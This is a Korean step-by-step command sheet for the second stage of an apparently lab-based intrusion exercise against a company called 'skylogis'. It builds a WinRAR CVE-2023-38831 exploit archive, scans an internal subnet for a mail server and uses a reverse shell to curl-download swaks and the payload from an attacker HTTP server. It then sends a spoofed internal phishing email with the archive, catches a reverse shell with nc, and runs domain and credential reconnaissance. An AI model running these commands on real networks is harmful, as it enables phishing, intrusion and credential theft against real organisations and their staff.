# Stage 2 — 복붙 명령어 모음

> Stage 1 셸이 살아 있어야 한다. 순서대로 복사-붙여넣기.

---

## 0. ZIP 빌드 (Kali)

```
cd ~/skylogis-killchain && python3 stage2-phishing-winrar/01-build-cve-2023-38831.py
```

> `build/` 폴더에 ZIP + payload.cmd 생성. SHA-256 기록.

---

## 1. 메일 서버 탐색 (웹 EC2 리버스셸)

> properties에서 DB=10.20.30.20, API=10.20.30.30 확인했으니 같은 대역 스캔

```
for i in 1 10 20 30 40 50; do nc -zv -w1 10.20.30.$i 25 2>&1; done
```

> 10.20.30.10에서 SMTP 25 열림 → 내부 메일 서버 발견

---

## 2. swaks + ZIP 반입 준비 (Kali)

Stage 1 rogue-jndi를 Ctrl+C로 끄고 (tmux:jndi), 같은 창에서:

```
cp /usr/bin/swaks ~/skylogis-killchain/stage2-phishing-winrar/build/
cp ~/skylogis-killchain/stage2-phishing-winrar/build/2026*.zip ~/skylogis-killchain/stage2-phishing-winrar/build/settlement.zip
cd ~/skylogis-killchain/stage2-phishing-winrar/build && python3 -m http.server 8888
```

---

## 3. swaks + ZIP 다운로드 (웹 EC2 리버스셸)

```
curl -s http://10.30.10.20:8888/swaks -o /tmp/swaks && chmod +x /tmp/swaks
```

> Kali에서 빌드된 ZIP을 `settlement.zip`으로 복사해 HTTP 서버에 올려둔다.

```
curl -s -o /tmp/settlement.zip http://10.30.10.20:8888/settlement.zip
cp /tmp/settlement.zip "/tmp/12월 결산 제출 문서.zip"
```

**확인:**

```
ls -la /tmp/swaks "/tmp/12월 결산 제출 문서.zip"
```

---

## 4. 피싱 메일 발송 (웹 EC2 리버스셸)

```
/tmp/swaks --to kang.hw@skylogis.co --from lee.jh@skylogis.co --server 10.20.30.10 --port 25 --h-From "이준호 <lee.jh@skylogis.co>" --h-Subject "12월 결산 서류 보내드립니다" --body "강현우 대리님, 안녕하세요. 물류운영팀 이준호입니다. 요청하신 12월 결산 관련 서류 정리하여 첨부드립니다. 확인 후 회신 부탁드립니다. 감사합니다." --attach "@/tmp/12월 결산 제출 문서.zip"
```

> `250 Queued` 확인. base64 블록이 긴지(ZIP 내용) 짧은지(경로 문자열) 확인.

---

## 5. 리스너 전환 (Kali)

Stage 1 nc를 Ctrl+C로 끄고 (tmux:listener), 같은 창에서:

```
nc -lvnp 4444
```

---

## 6. 사용자 행위 (SKY-PC01 — 강현우 역할)

1. Thunderbird 열기 → `kang.hw@skylogis.co` 메일 확인
2. 첨부 `12월 결산 제출 문서.zip` 저장
3. WinRAR로 열기 → `결산 요청서.pdf` 더블클릭 (압축 풀지 않고 WinRAR 안에서)
4. 더블클릭 시각 기록 (UTC)

---

## 7. PC 정찰 (Kali ncat에 도착한 SKY-PC01 셸)

```
whoami /all
ipconfig /all
nltest /dclist:skylogis.local
net group "Domain Admins" /domain
```

```
cmdkey /list
dir "%APPDATA%\Thunderbird\Profiles\" /s /b | findstr logins.json
```

---

## 완료 확인

- [ ] swaks + ZIP 반입 성공
- [ ] 피싱 메일 발송 완료 (250 Queued)
- [ ] SKY-PC01 리버스셸 획득 (EMP-014 강현우)
- [ ] PC 정찰 완료 (도메인 정보)
- [ ] 시각 기록 (메일 발송, 클릭, 셸 연결)
